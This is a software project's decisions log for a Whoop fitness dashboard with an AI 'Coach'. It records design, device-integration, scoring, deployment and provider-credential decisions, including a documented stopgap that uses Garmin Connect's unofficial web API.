# Decisions Log

**Closed on 2026-12-10.** New decisions go in their own file, `docs/decisions/YYYY-MM-DD-<slug>.md` (see `README.md` here): every PR adding an entry at the top of this one file conflicted with every other. The entries below stay as the record up to that date; to supersede one, write a new file and flip that entry's Status.

Running log of architectural, scope, and process decisions for the Whoop Dashboard project, newest at the top.

---

## 2026-12-10: Coach chat bends two design rules: a question bubble, and a pixel wave that loops while Coach works

**Decision:** Three picks from the Coach chat mockups (artifact `coach-chat-components-934417`, items 7B, 8A and 9A). (1) **Question bubble (7B):** the reader's question sits right-aligned in a bubble filled with the existing `ground` token, regular weight, 20 pt continuous corners; no new color token. This ends the design system's "no bubbles, the question is semibold" rule for the question only; answers still have no surface. (2) **Pixel wave (8A):** iOS gets the web Coach's old `CoachActivityMark` (0ba43c2d), ported exactly as `CoachPixelWave`: 3 × 3 ink squares of 4 pt, 1.5 pt gap, a 650 ms wave from the middle-left square to the right corners, each square delayed (column + |row − 1|) × 90 ms. It loops only while Coach works, stops when the answer starts, and is a still glyph under Reduce Motion. This is the one exception to "Nothing loops or pulses afterwards"; it replaces the breathing 8 pt dot. The web keeps its shimmering working line (#761) and does not get the grid back. (3) **One status line (9A):** while Coach works only the current status shows, 13 pt `ink2` beside the wave (new `statusLine` type role, SF Pro 13/18), each new status replacing the last. When the answer starts streaming the line becomes the existing "Read …" sentence, which still opens to one line per call and the notes.

**How status stays out of the answer:** the server now holds each segment of text that could come before a tool (`apps/web/src/lib/coach/status-stream.ts`, wired in `persistence.ts` for every provider) and streams it as a new SSE event `status` (`{text}`, the whole line so far). A tool starting makes it a work-log note, as before. It becomes answer text (`text_delta`, sent once in full, then passed through) as soon as it is clearly an answer: a second line or paragraph, a list, heading, table, quote or code block, more than 200 characters, or the end of the turn. Stored messages and the work log are unchanged, so old threads render as before. Old clients ignore `status`: they show "Thinking…" until a tool starts or the answer arrives. Clients still fold narration that arrives as text when a tool starts (older servers, and notes longer than the hold).

**Rationale:** George picked these from the approved mockups. The bold left-edge question read as Coach's own heading; a static dot looked stalled on a long turn; and status text streamed at 17 pt read as the start of the answer. The cost of the hold is that a short answer with no tools, or the first words of an answer, show in the status line until they read as an answer (at most 200 characters), then move into the answer.

**Status:** active; supersedes "No bubbles" and the no-loop part of Motion in `docs/design/coach-design-system.md`, for these two cases only.

**References:** `apps/ios/Sources/CoachWorkLogView.swift` (`LiveCoachWorkView`, `CoachWorkingLine`, `CoachPixelWave`), `apps/ios/Sources/CoachStreamText.swift`, `apps/ios/Sources/ChatView.swift` (`ChatQuestionBubble`), `apps/web/src/lib/coach/status-stream.ts`, `apps/web/src/lib/coach/persistence.ts`, `apps/web/src/app/api/chat/route.ts`, `apps/web/src/components/coach/useChatSend.ts`, `apps/web/src/components/coach/CoachWorkDisclosure.tsx`, `docs/design/coach-design-system.md`

---

## 2026-12-10: Coach model sheet uses segmented controls and is two pages on iPhone Duo; threads can be renamed

**Decision:** (1) The model sheet's providers and its reasoning levels are the app's segmented control. This replaces the row of provider words (`Lens`) and the stepped reasoning track of 2026-12-09. More than five choices (Anthropic's six reasoning levels), or names that don't fit on one line, are one pop-up button on the same track, not a row per choice: checked rows under the model list read as more models. The label is always "Reasoning" and one caption names the model. A broken provider is marked on its segment and its fix sits under its status caption; "Check providers again" is the footer and does not depend on the listed provider. (2) On a compact width the sheet is as tall as its tallest provider's list and reasoning, so a provider tap never resizes it; reasoning follows straight under the listed models and a shorter list's spare room is at the sheet's end, not in its middle. On iPhone Duo's open display it is two pages around the hinge: providers and models, then reasoning; a provider page pushed inside it has its name on the first page and its groups on the second. (3) A thread can be renamed: `PATCH /api/threads/[id]` with `{ "title" }`, owner-only, 1 to 120 characters after trimming, and it leaves `updated_at` alone so a rename never reorders the list. An automatic title never replaces one a person chose: `setChatThreadTitle` writes only while the thread has no title or still carries the derived title the generated one refines, so a rename made while the first reply streams survives. (4) Beside a fold the Coach sidebar keeps the 2026-11-15 behaviour restored in #783 (opens as the left page, hides, drags narrower). While its edge rests on the fold the crease is the divider (no hairline) and the whole fold band is the resize handle, so a drag that starts there moves the edge and never swipes a row; the list ends where the band starts, so swipe actions end with the row. (5) A picked thread whose transcript is not in memory is waited on for 120 ms; then a drawer closes at once and its page slides home empty until the transcript arrives (600 ms from the tap at most), rather than holding the tap unanswered or sliding home a conversation that fills in and scrolls on the way. A pick made over the search keyboard is put on the page once the keyboard has gone (350 ms at most). (6) From the chat the model sheet is presented by Coach's shell (`CoachModelSheetHost`), which outlives the composer's model button: opening or folding the device no longer presents the sheet again from its first page, so a pushed key page and a key typed there are kept.

**Rationale:** The round 2 audit found the provider words' only selected state was weight, the reasoning header read as three competing values ("High  Thorough" over "Low … High"), actions looked like model rows, 170 pt of empty sheet sat between the list and the track, and on the open Duo the sheet's title, selected row and track all ran across the crease. Titles are auto-generated and the list is the only place one appears, so there was no way to fix a bad one.

**Status:** active, except reasoning as a segmented control or pop-up, superseded by `2026-12-11-reasoning-is-a-stepped-track.md`; supersedes the model sheet's lens and track from 2026-12-09.

**References:** `apps/ios/Sources/CoachModelPicker.swift`, `apps/ios/Sources/ThreadListView.swift`, `apps/ios/Sources/CoachView.swift`, `apps/ios/Sources/ChatTranscriptCache.swift`, `apps/web/src/app/api/threads/[id]/route.ts`, `docs/design/coach-design-system.md`

---

## 2026-12-10: Coach workouts reach the Garmin watch through Garmin Connect's unofficial web API (a stopgap behind one adapter)

**Decision:** The Coach can turn a training plan into structured Garmin workouts that appear on the user's watch. Garmin's official Personal API (the per-user key from 2026-12-02) is read-only, so delivery signs in to Garmin Connect the way the Garmin Connect apps do (the flow garth, python-garminconnect and garminconnect-js reproduce) and uses its private `workout-service` and `device-service` endpoints. The owner knows this is unofficial, can break without notice, and is against Garmin's terms; it stays until the official Training API (Startup developer tier) is approved. All of it sits behind one adapter, `apps/web/src/lib/garmin/connect-web/` (`WorkoutDeliveryAdapter` in `adapter.ts`); the official API replaces it by implementing the same interface (its `sendToDevice` can be a no-op). Nothing outside `workout-delivery.ts` and `garmin-workout-tools.ts` imports it.

**How delivery reaches the watch:** Tools that only create a workout and put it on the Garmin calendar never reach the watch: the watch pulls scheduled workouts about a week ahead and nothing triggers a device send. So each workout is (1) created in the user's Garmin workout library, (2) scheduled on its date, and (3) when dated within 7 days, explicitly sent to the primary device ("Send to Device", `device-service/devicemessage/messages`). A daily top-up on the 30-minute keepalive tick sends each calendar entry that has newly come within 7 days and was never sent (bounded to 90 s, a failed send is recorded and retried after 3 hours, it runs after the response and never blocks the Whoop refresh). The Coach gets an honest per-workout status (`sent_to_device`, `scheduled`, `created`, `failed`) and is instructed to say the watch picks it up on its next sync, never that it is on the watch. `scheduled_workouts` (additive, `user_id`-scoped, unique per user, date, name) keeps the Garmin ids even after a failed step, so a retried tool call resumes instead of duplicating, and a changed workout under the same date and name replaces the old one.

**Credentials:** The Garmin password is read from one request body, used for one sign-in POST and dropped: never stored, logged, returned or put in an error. Only the OAuth1 grant (the long-lived part, about a year) and the OAuth2 bearer are kept, encrypted with the vault like every other provider key (`integrations`, provider `garmin_connect`; `raw` stays NULL because it is stored unencrypted). The OAuth2 token is refreshed from the OAuth1 grant without the password; a refused refresh (or a 401/403 from Garmin) sets `needs_reauth` and the Settings card offers "Reconnect Garmin Connect". Garmin two-step verification is supported: the password step returns `needs_mfa` and holds the half-finished SSO session in server memory for 5 minutes, keyed by the user who started it (no password in it), for the code in a second call. A failed sign-in is never retried automatically, and a per-user guard refuses further attempts after three wrong passwords in 15 minutes, after any 429 or 403, and within 5 seconds of the last try, so we do not get an account locked. No new dependency: OAuth1 HMAC-SHA1 signing is about 40 lines on `node:crypto`, the rest is `fetch`. The app's OAuth consumer key is Garmin Connect's own public app identity; it is fetched from garth's published file, or set with `GARMIN_CONNECT_CONSUMER_KEY` and `GARMIN_CONNECT_CONSUMER_SECRET`.

**Risks:** Garmin can change the sign-in page, the endpoints or the payloads, or block the server's IP or client, and each of those shows up as a failed workout or a sign-in error rather than a silent loss (every Garmin failure is recorded on the row and reported). Using it can breach Garmin's terms, and a user who signs in hands their credentials to this server for one request. The pending-MFA state and the sign-in guard live in one process's memory (like the existing Garmin token cache), so a restart mid-MFA means starting again. Not verified live when written (no Garmin account was available): the pace-range value order, the device-message payload and the primary-device endpoint are single constants (`workout-json.ts`, `connect-web/api.ts`) to fix if Garmin disagrees.

**Status:** active; a stopgap, to be replaced by the official Garmin Training API behind the same adapter. iOS gets a Settings row and the Plans list in a follow-up that uses the same routes with its bearer token.

**References:** `apps/web/src/lib/garmin/connect-web/`, `apps/web/src/lib/garmin/workout-delivery.ts`, `apps/web/src/lib/db/scheduled-workouts.ts`, `apps/web/src/lib/coach/garmin-workout-tools.ts`, `apps/web/src/app/api/connectors/garmin-connect/`, `apps/web/src/app/api/scheduled-workouts/route.ts`, `apps/web/src/app/(dashboard)/settings/GarminConnectCard.tsx`

---

## 2026-12-10: iOS Settings reworked: one set of parts for every page, opened from any tab

**Decision:** (1) Settings is grouped as Devices, Coach, Provider keys, Preferences, Data, About, Sign out, and "What's new" is a link on the title's line. Devices lists one row per device the server reports, with "Main", "Connected", "Connect", "Open Health" or "Reconnect needed" as its value, and the row is the device's one action: Whoop opens its sign-in page, Garmin the key sheet, an unconnected Apple Health asks for Health access. iOS shows its Health sheet once and never says whether reading was allowed, so after that an Apple Health with no data opens the Health app instead of offering the same Connect. A "Main device" row under them opens the page that chooses the main device, and is shown only when there is a choice (two connected devices, or none chosen yet); with one device its own row already says "Main". A "reconnect Whoop" push opens the Whoop page itself. (2) Every page Settings opens (Main device, Whoop, Instructions, a provider key, ChatGPT) is built from the same parts as Settings itself (`SettingsPage`, `InsetGroup`, `SettingsRow`): the drawn title, one text edge, a page's one primary action as the ink capsule on the groups' leading edge, a destructive action alone on its own surface in the danger color. A page that takes typed input (Instructions, a provider key) has Save in the system bar, where the keyboard never covers it. Bar actions are a symbol with a spoken name (a checkmark for Save and Connect, an X for Cancel): on iPhone Duo a symbol sits on the side rail under Back, while a text label opens a horizontal bar and pushes the page's title down. The Garmin key sheet uses the same two bar items. A saved Instructions page returns to Settings, whose row quotes the saved text. No system `Form`. (3) The distance unit is chosen in place with the app's segmented control instead of a system menu; at accessibility text sizes it becomes one row per unit with a check. A row's value drops under its name when the two don't fit on a line, and the name is never squeezed. A value on a row that opens nothing (Version) ends on the row's trailing edge. (4) Settings is still a pushed page (2026-12-08), but it is pushed onto the stack of the tab it was opened from, Coach included, so Back returns to where the person was. Today, Activity and Plans carry the account button; Coach has no button of its own on this branch: it opens through `RootView`'s `showsSettings` (⌘, today; a row in the Coach list is the shell work's to add). On a compact width Settings is pushed over whichever Coach column is in front, so Back returns to the list when it was opened from the list. (5) The unit is saved one request at a time (`PendingChoice`), so quick taps always end on the last pick. (6) A Notifications row that has never asked requests permission in the app; iOS Settings has no entry for the app until it has. The row never waits on a spinner: until the permission has been read it opens iOS Settings. (7) In portrait on the inner display each column of groups flows down the upper page and carries on under the fold band (`FoldFlowColumn`): a group that would reach the band starts on the lower page, so a group that grows pushes the next one down and nothing is drawn on the fold.

**Rationale:** The page was one flat list with a stock menu, a Version value that looked indented (a chevron's width was reserved on a row with no chevron), child pages in three different styles, and rows that disagreed with the pages they opened (Apple Health "Manage" against "Not connected"; a rejected key whose page said "connected"). Opening Settings from Activity jumped to the Today tab. A sheet was already rejected on 2026-12-08.

**Status:** active; supersedes the "values end in one column whether or not the row has a chevron" part of 2026-12-09. Feature flags are not part of this: the runtime flag system and iOS Settings → Features were removed on main in #774 to #776.

**References:** `apps/ios/Sources/SettingsView.swift`, `apps/ios/Sources/CoachAccountSettings.swift`, `apps/ios/Sources/Devices/DevicesView.swift`, `apps/ios/Sources/WhoopConnectorCard.swift`, `apps/ios/Sources/RootView.swift`, `docs/design/coach-design-system.md`

---

## 2026-12-09: Garmin can be a main device

**Decision:** Garmin joins Whoop and Apple Health as a main-device choice. A user who wears only a Garmin pastes their own Garmin personal API key (created at `connect.garmin.com/app/settings/personalApiToken`) and Garmin then supplies their sleep, HRV, resting heart rate and, when Garmin has one, a recovery-type score. This supersedes, for Garmin-main users only, the 2026-12-04 decision "Whoop stays the all-day source; Garmin supplies per-run detail and VO2 max", and the "Garmin is never a main device" line of the 2026-12-09 one-main-device entry. For a user whose main device is Whoop (or Apple Health) nothing changes: Garmin still only adds activities and VO2 max.

**How:** Same seam as Apple Health. Additive tenant-scoped tables `garmin_recovery`, `garmin_cycles`, `garmin_sleep`, `garmin_daily_summary` mirror the Whoop column shapes, `forDaily` maps a Garmin main user's `FROM recovery|cycles|sleep|daily_summary` onto them (`toGarminDailySql`), and the Morning Brief, health context, Coach prompt note and `/api/me/devices` (`hrv_metric` is `rmssd`) follow. `runGarminSync` pulls the daily wellness for every connected Garmin user, so choosing Garmin as main shows history at once: 90 days on the first run (and a once-a-day retry while history stops short of that), then a rolling 14 days, inside a 60 second budget, newest 31-day chunk first. The tables are in the account-merge conflict list (survivor wins). Garmin counts as connected once its key is stored.

**Endpoints (Garmin Personal API, read-only):** `/sleep-service/sleep/dailySleepSummariesByDate` (31 days a request) gives stages, window, Sleep Score, need, respiration and awake count; `/hrv-service/hrv/daily/{from}/{to}` (90 days) gives the overnight HRV average; `/usersummary-service/v2/dailysummaries` (90 days) gives resting and max heart rate, active calories, stress, steps; `/wellness-service/wellness/bodyBattery/reports/daily` (31 days) gives the timestamped Body Battery samples. Training Readiness, SpO2 by day, the single-day sleep/stress/respiration paths and the older Garmin Connect sleep paths answer 404 or are not on the Personal API, so none is used.

**What is real and what is NULL:** Sleep stages, duration, efficiency (asleep over the sleep window), respiratory rate, disturbances (awake count) and sleep need are Garmin's. `performance` holds Garmin's Sleep Score (0-100), labelled as such to the Coach, not Whoop's sleep performance. `hrv` is Garmin's overnight average (RMSSD-based, like Whoop's, so `hrv_metric` is `rmssd`). `rhr` is the day's resting heart rate. `recovery_score` is Body Battery at wake (the first Body Battery sample at or after the night's sleep end, within three hours) and is NULL whenever there is no such sample; nothing is estimated, and Today, the Coach and the health context name it Body Battery, never "recovery". Strain is always NULL: Garmin has no equivalent and stress is not strain. Consistency and SpO2 are NULL. Steps for a Garmin-main user are not yet served from Garmin (the steps readers still use Whoop or Apple Health sources).

**Rationale:** George has friends who wear only a Garmin, and Garmin's own data (sleep, HRV, resting heart rate, Body Battery) covers what a main device has to supply. A personal API key per person keeps the setup free of a Garmin developer-program partnership. Body Battery at wake is the only readiness-type number the API gives; showing it under its own name is honest, and leaving the score NULL when it is missing keeps the rule that no number is invented.

**Status:** active; supersedes the Garmin-is-never-main parts of 2026-12-04 and the 2026-12-09 one-main-device entry, for Garmin-main users only. The "nothing is estimated" rule, and Body Battery at wake and Garmin's Sleep Score filling the score columns, are superseded by `2026-12-10-garmin-scores-are-calculated-by-coach.md`

**References:** `apps/web/src/lib/garmin/daily.ts`, `daily-client.ts`, `daily-sync.ts`, `daily-store.ts`, `apps/web/src/lib/garmin/__fixtures__/daily/` (synthetic: invented values and dates, same shapes as the API; the repo is public, so no real health data is committed), `apps/web/src/lib/db/daily-source.ts`, `apps/web/src/lib/db/connected-devices.ts`, `apps/web/src/app/(onboarding)/welcome/WelcomeClient.tsx`, `apps/ios/Sources/Devices/`

---

## 2026-12-09: Coach calculates its own scores for an Apple Watch main device

**Decision:** Apple has no recovery, strain, sleep performance, sleep need or consistency score, so for a user whose main device is Apple Health, Coach calculates its own from the raw measurements the phone uploads and stores them in the same `apple_*` columns the Whoop scores use (`lib/healthkit/apple-scores.ts`), recalculated on every HealthKit upload and when a HealthKit workout lands. Every reader, page, the Morning Brief and the Coach tools pick them up unchanged. They keep Whoop's names and scales, with a note: "Calculated by Coach from Apple Health." under the score on the web and iOS Today hero (`recovery_hero.score_note` on `/api/ios/dashboard`), and the Coach prompt and health context say they are Coach's calculations, never Whoop scores. Formulas, each against the person's own history: **recovery** 1-99 from ln(HRV) and resting HR as z-scores against the previous 30 days (at least 4 days needed, else null while the baseline forms), 0.65/0.35 weighted, through a normal CDF so a typical day reads 50, then 80% that and 20% sleep performance; **strain** 0-21 as 21 x (1 - e^(-load/107)), load = Banister TRIMP of the day's workouts (HealthKit heart-rate series, else average HR x duration; max HR from the user's highest daily max, 160-210) plus 0.08 x active calories outside workouts; **sleep need** 8 h + half of last night's shortfall below 8 h (at most 1 h) + up to 45 min for yesterday's strain above 8; **sleep performance** asleep (light + deep + REM) over need, at most 100; **consistency** 100 minus the average bed/wake deviation from the previous four nights, scaled to 0 at two hours.

**Rationale:** George's call (2026-12-09), reversing the "none is invented" rule from the same day: an Apple Watch-only tester otherwise gets an empty recovery ring, Recovery Drivers and strain target, which is most of the app. Same names plus a note (rather than "Readiness"/"Load") keeps every screen and the Coach working unchanged; the note and the prompt keep anyone from mistaking them for Whoop's. Simple, documented formulas over a black box so the Coach can explain a number.

**Known limits:** Strain has no all-day heart-rate stream, so everyday activity comes from active calories (which scale with body size). Per-workout strain for HealthKit-only workouts is not calculated yet. HRV is SDNN, so recovery stays comparable only within one person. Only the Today hero carries the note; other screens show the number unlabeled.

**Status:** active; supersedes the "no score is invented" part of "One main device supplies daily metrics" (2026-12-09)

---

## 2026-12-09: Auto-deploy green `main` from a pull-based deployer on opti (#763)

**Decision:** `main` deploys itself. A systemd timer on opti (`whoop-auto-deploy.timer`, every ~2 min) runs `scripts/auto-deploy`, which deploys main's HEAD with `scripts/deploy --ref <sha>` once that sha's newest **Web CI** run concluded `success`. It never deploys a pending, failed or cancelled run; it backs off a sha that failed to deploy (no retry loop) and opens a GitHub issue; it does not redeploy a sha prod was rolled back from; `~/.local/state/whoop-auto-deploy/paused` pauses it; it skips while the on-box deploy lock is held. History lands in `deploys.jsonl` on opti, shown by `scripts/coach deploys`. `scripts/deploy` itself is unchanged and stays the manual path.

**Rationale:** Prod sat four commits behind `main` on 2026-12-09 (#743, #759, #757, #761), the same invisible-drift failure the 2026-07-28 "Deploys must be verified" entry was about. Of the options in #763, pull-based wins because the repo is public: a self-hosted runner would let a workflow change in a PR run code on the box, and a GitHub Action pushing over Tailscale needs a tailnet credential stored on GitHub plus a fleet-free deploy rewrite. Pulling needs no inbound access and no new secrets (opti's existing `gh` login and `fleet`), and only code that is on `main` and green can reach prod. Only HEAD is considered: Web CI's `cancel-in-progress` on `main` means two quick merges leave one green run, the newest (confirmed on 2026-12-09: the main runs for #759, #761 and #741 were cancelled by the next push; #762 went green).

**Status:** active

**References:** #763, `scripts/auto-deploy`, `systemd/whoop-auto-deploy.{service,timer}`, `tests/test_auto_deploy.py`, `scripts/coach deploys`, `docs/operations/environment-and-deploy.md`; builds on the 2026-07-28 verified-deploys entry.

---

## 2026-12-09: Each Coach account brings its own inference

**Decision:** Every account other than the operator uses its own credentials for Coach: a personal Anthropic or Cursor key, or its own ChatGPT plan connected from Settings on the web or iPhone. The shared `ANTHROPIC_API_KEY` and `CURSOR_API_KEY` serve only the `ADMIN_APPLE_SUB` account by default (`COACH_SHARED_KEYS=all` restores the old shared behavior for single-user installs and local dev). In-app ChatGPT grants are stored encrypted per user in `user_settings.chatgpt_connection`. The server starts the OAuth attempt and keeps the PKCE verifier. OpenAI's sign-in only redirects to `127.0.0.1`, so the iPhone app listens on loopback during the sign-in sheet and the web asks the person to paste the unreachable callback address. Sign-up stays open. Without the server keys, a new account can't spend the operator's money.

**Rationale:** Family members should be able to sign up and use Coach on their own plan, and any server-key fallback for them would bill the operator. OpenAI binds each issued ChatGPT client to one user and documents only a loopback callback. The operator's own Mac-authorized server-file grant keeps working; an in-app connection takes precedence for the same account. OpenAI's docs cover open-source and locally hosted apps, and send paid or remotely hosted apps to an interest form. Serving family from this free, self-hosted, open-source install, with each person on their own plan, is the operator's call. Revisit it if the project is ever offered more widely.

**Status:** active

**References:** `apps/web/src/lib/coach/shared-keys.ts`, `apps/web/src/lib/coach/chatgpt-connections.ts`, `apps/web/src/app/api/me/chatgpt/`, `apps/ios/Sources/ChatGPTConnection.swift`, `docs/operations/environment-and-deploy.md`

---

## 2026-12-09: Coach supports personal ChatGPT plan usage through Responses

**Decision:** Add ChatGPT as an optional provider for the personal self-hosted installation. Authorize ChatGPT plan usage through OpenAI’s loopback flow on the operator’s Mac and import the grant into protected server storage bound to the configured Apple admin. The server owns token renewal, model discovery, and Responses streaming. Apple signs the operator into Coach and the existing provider picker selects a ChatGPT model from the connected account.

**Rationale:** OpenAI now documents plan-funded inference for eligible self-hosted integrations. Coach can reuse its tenant-scoped tools and keep its conversation history in SQLite. The November 28 decision still governs coding-agent runtimes. The ChatGPT integration uses the Responses API directly.

**Status:** active

**References:** `apps/web/scripts/chatgpt-setup.ts`, `apps/web/src/lib/coach/chatgpt-provider.ts`, `docs/operations/environment-and-deploy.md`, [OpenAI self-hosted setup](https://developers.openai.com/siwc/token-sharing-open-source/self-hosted-vms)

---

## 2026-12-09: iOS work is done when its TestFlight build has processed

**Decision:** A change that touches `apps/ios` is finished only when a TestFlight build containing the merged commit has finished processing, not when the PR merges. After merging, the agent runs `scripts/ios-beta.py <merged-sha>` (App Store Connect key on the Mac mini, `~/.appstoreconnect/asc.env`). It reuses the Beta run for that commit, or starts Beta on `main` if Xcode Cloud didn't start one, waits for the archive and TestFlight processing, and reports the build number. A failed run or failed processing is still open work.

**Rationale:** #752 merged at 14:25 and Xcode Cloud started no Beta run for it. The newest TestFlight build (247) came from an earlier merge, so George would have tested a build without the fix. Build numbers come from Xcode Cloud's global counter and can't be predicted, so the only reliable answer to "which build has my change" is to wait for the run and read its build.

**Status:** active

**References:** `scripts/ios-beta.py`, `tests/test_ios_cloud_beta.py`, `apps/ios/CI.md` (Delivery acceptance), `AGENTS.md`

---

## 2026-12-09: The web gets an Activity log, run detail, metric history and Year; the pages they merge are removed

**Decision:** The web follows the iOS Activity design. (1) `/activity` is the training log: the hero is the current Monday-to-Sunday week (last week when this one is empty), its figure running distance when the week has runs and training time otherwise; a 12-week running-distance landform in `run` with a "Previous best" line; the week's sessions as rows, newest first, same-sport same-day sessions collapsed into one row and a bold label from strain 10; history one week heading at a time, loaded six weeks per scroll through `?weeks=`; a lens of All sessions, Runs, Steps and Other, matching iOS (2026-12-09, PR #744). Steps is not a session filter: it shows everyday walking from the daily step count (walks are rarely recorded as sessions). Its hero is the week's daily average ("Steps a day, this week.", with the week's total steps and walking-plus-running distance beneath), its rows one per day, newest first, as "12,480 steps" over "5.8 mi" with a 10,000-step day bold, its ground the 12-week series of daily averages ("12-week avg 8,412 a day"), and each earlier week's heading ("Averaged 8,412 steps a day.", "27.4 mi on foot.") opens `/history/steps`. Recorded walks sit under Other with every other non-run session. The Steps data is the same `steps` and `steps_by_week` that `GET /api/ios/activity` returns, from the shared `loadActivity`, so the phone and the browser read one payload; an old `?lens=walks` link opens Steps. (2) `/workouts/[id]` is the run and session detail: a route plate (the existing MapLibre map, muted, under an SVG route colored per segment by heart-rate zone at 60/70/80/90 percent of max, with mile beads and start and end marks, the heart-rate line against its average, and elevation as the lower edge); with no route it collapses and the page leads with distance or time. (3) `/history/[metric]` for recovery, sleep, strain, steps, hrv and rhr: the average is the figure, the days are the landform (sigma 0.8 days for 30, 2 for 90, 5 for a year), best and lowest days and related vitals are rows, a lens of 30 days, 90 days and Year. (4) `/activity/year`: sessions this year as the hero, records with dates, weekly sessions as ground under a month ruler. Today's figure and rows link to metric history.

**Removed:** `/workouts`, `/weekly`, `/load`, `/stats`, `/stats/[sport]`, `/records`, `/year`, `/recovery`, `/sleep`, `/strain` and `/steps`, with their components, flag modules and tests. They redirect permanently from `next.config.ts` (`lib/redirects.ts`): the training pages to `/activity`, records and year to `/activity/year`, the four daily metrics to `/history/<metric>`; the query string passes through. `/recovery/drivers`, `/sleep/regularity` and the other unlisted pages stay and move into More. The top bar no longer carries a range picker (history pages own their lens). Kept: every lib, query and API route the iOS app or a Coach tool reads, including the weekly, load, year and outlook endpoints, so their flags stay. The flags whose only surface was a removed page (RECORDS_PAGE, RECOVERY_CALENDAR, CHART_MARKERS, STRAIN_TARGET, SIMILAR_WORKOUTS) are removed from the registry.

**Judgment calls:** The rich Garmin metric cards (VO2 max trend, running dynamics), the similar-workouts card and the cardiac-drift card are dropped with the old workout page; the run page shows pace, heart rate and strain, with Garmin's heart rate when there is one and Whoop's named in the note when they differ by 3 bpm or more. "Ask Coach about this run" opens `/coach` without a prefilled prompt. The Year page's hardest-session row is the all-time strain record, because the stats endpoint has no yearly one. Year has no vitals rows: nothing returns the year's best recovery, HRV or resting heart rate. Instead it carries consistency rows (weeks with training, longest streak, best recovery week).

**Rationale:** George wants the web to match the app. A page per metric with its own cards is the dashboard the design system replaced; one template for the daily metrics and one log for training says the same thing with less to maintain. Redirects keep old bookmarks, alert links and Coach answers working.

**Status:** active; builds on the web design foundation entry above

**References:** `apps/web/src/lib/activity/` (format, log, run-geometry, run-detail, metric-history, year, server), `apps/web/src/lib/ios/activity-loader.ts`, `apps/web/src/lib/ios/workout-detail.ts`, `apps/web/src/lib/redirects.ts`, `apps/web/src/components/activity/`, `apps/web/src/components/coach-ds/Screen.tsx`, `apps/web/src/app/(dashboard)/activity/`, `apps/web/src/app/(dashboard)/history/[metric]/`

---

## 2026-12-09: The web adopts the Coach design system: a quiet rail, and Today replaces Overview

**Decision:** `apps/web` follows `docs/design/coach-design-system.md`, the same system as iOS. (1) Tokens: canvas, ink, ink2, ink3 and ground, the recovery state fills, running blue and the zone colors, and the type roles are CSS custom properties in `src/styles/coach-tokens.css`, applied app-wide on the dashboard, auth and onboarding layouts. Light is the default; dark follows `prefers-color-scheme`, and `data-theme` on `<html>` overrides it. The Quiet Instrument names (`--bg`, `--surface`, `--text`, and the rest of `styles/tokens.css`) still resolve, so the pages that were not redrawn keep working, but now map onto canvas and ink with no tinted surfaces; the aurora, glow and gradient brand mark are gone, and so are the Geist fonts and the hardcoded dark theme. (2) Primitives in `src/components/coach-ds/` (`MarginRow`, `Landform`, `InkCapsule`, `Lens`, `WeekHeading`) with the landform math as a pure module (`lib/coach-ds/landform-shape.ts`) pinned to values computed from the Swift algorithm (`fixtures/landform_reference.py` is the transcription used while no Swift toolchain was available). (3) Shell: a quiet rail (Today `/`, Activity, Coach, Plans, Settings) on wide screens and a bottom bar on a phone, replacing the sidebar and the four-tab bar. Activity links to `/workouts` until the training log exists on the web. The command palette, the alerts badge and every flag-gated page stay reachable (under More in the rail and the sheet). No page was deleted. (4) Today replaces Overview at `/` for everyone, and the `TODAY_HOME` flag is retired (the current-local-day-only rule from 2026-12-06 stays). Its numbers come from the same lib functions as `GET /api/ios/dashboard`, so web and phone agree; the Whoop setup and reconnect states are one quiet line under the date, and the timezone backfill and the onboarding redirect stay.

**Judgment calls:** The Morning Brief card and the AI insight card are no longer on the home page: the figure, a one-sentence caption that says what drove it, and the "Review with Coach" capsule do that job, and the page keeps one focal point. Their routes and components that are still imported stay; the unimported overview cards were deleted. On a wide window the landform stands under the left page and stops at the fold, as on iOS landscape, rather than spanning the whole width, because rows on the right page would otherwise cross it. The capsule opens `/coach` as is: Coach has no prefilled-prompt entry yet. Sleep on Today is time in bed, to match iOS. The "Yesterday and earlier days" row appears only when `DAY_DETAIL=1`, because `/day` 404s without it.

**Rationale:** George wanted the web to look like the app, not like a separate dashboard, and the iOS system had already replaced the Warehouse look (2026-12-07). Doing tokens, primitives, the shell and Today first gives the rest of the pages, in the next two changes, one vocabulary to adopt instead of a mixed result.

**Status:** active; replaces the Overview home and the `TODAY_HOME` gate from 2026-12-06

**References:** `docs/design/coach-design-system.md`, `apps/web/src/styles/coach-tokens.css`, `apps/web/src/styles/coach-shell.css`, `apps/web/src/components/coach-ds/`, `apps/web/src/components/chrome/` (`Rail.tsx`, `TabBar.tsx`, `nav-model.ts`), `apps/web/src/components/today/`, `apps/web/src/lib/today-page.ts`, `apps/web/src/lib/coach-ds/`

---

## 2026-12-09: One main device supplies daily metrics; other devices add workouts

**Decision:** A user has exactly one main device, chosen from Whoop, Oura or Apple Health (Apple Watch). It supplies every daily metric: sleep, recovery/readiness, HRV, resting heart rate and strain. Onboarding will ask for it; Settings will let the user connect more devices and toggle which connected one is main. There is no per-metric source picking. Every non-main device only contributes workouts (Garmin and Apple Health workouts already merge into Whoop workouts this way). Garmin stays a pasted Personal API key, is never a main device, and stays workouts and VO2 max only. This first change is the foundation only, behind `MULTI_DEVICE=1` (default off): a nullable `user_settings.primary_device` column (`whoop` | `oura` | `apple_health`; NULL means "infer": Whoop when the user has a Whoop connection or any Whoop daily row, else no main device), a connected-devices read model (`getConnectedDevices`: per device connected, main-capable, main, last data date; Apple Health counts as connected once any HealthKit-sourced row exists; Oura never reports connected yet), and `GET`/`PUT /api/me/devices` (PUT validates the device is known, main-capable and connected). The first data source follows below (Apple Health, 2026-12-09, same entry); onboarding and Settings UI are separate work.

**Read seam:** Whoop data stays in `recovery`, `sleep`, `cycles` and `daily_summary`, untouched (the production database is never recreated, so nothing is migrated or copied). Every daily reader in `lib/db` (`recovery`, `sleep`, `strain`, `summary`, `prs`, `recovery-drivers`, and the Morning Brief snapshot) now takes its handle from `forDaily(userId)` in `lib/db/daily-source.ts` instead of `forUser(userId)`. `forDaily` resolves the user's main device and returns the plain `forUser` handle for Whoop, or an empty handle for any other main device (or none), so a user who moves to Oura never sees stale Whoop numbers as their daily data. With `MULTI_DEVICE` off it resolves to Whoop without a query, so behaviour is byte-identical for everyone. Workouts, steps and every other non-daily table keep using `forUser`, because non-main devices still add those. When Oura or Apple Health daily tables land, they add one branch to `forDaily` (and their own tables); no reader changes again. Considered and rejected: a `daily_metrics` table keyed by device (would mean copying or migrating live Whoop rows), and a guard at the top of each reader (about 30 places to keep in sync, the thing this seam removes).

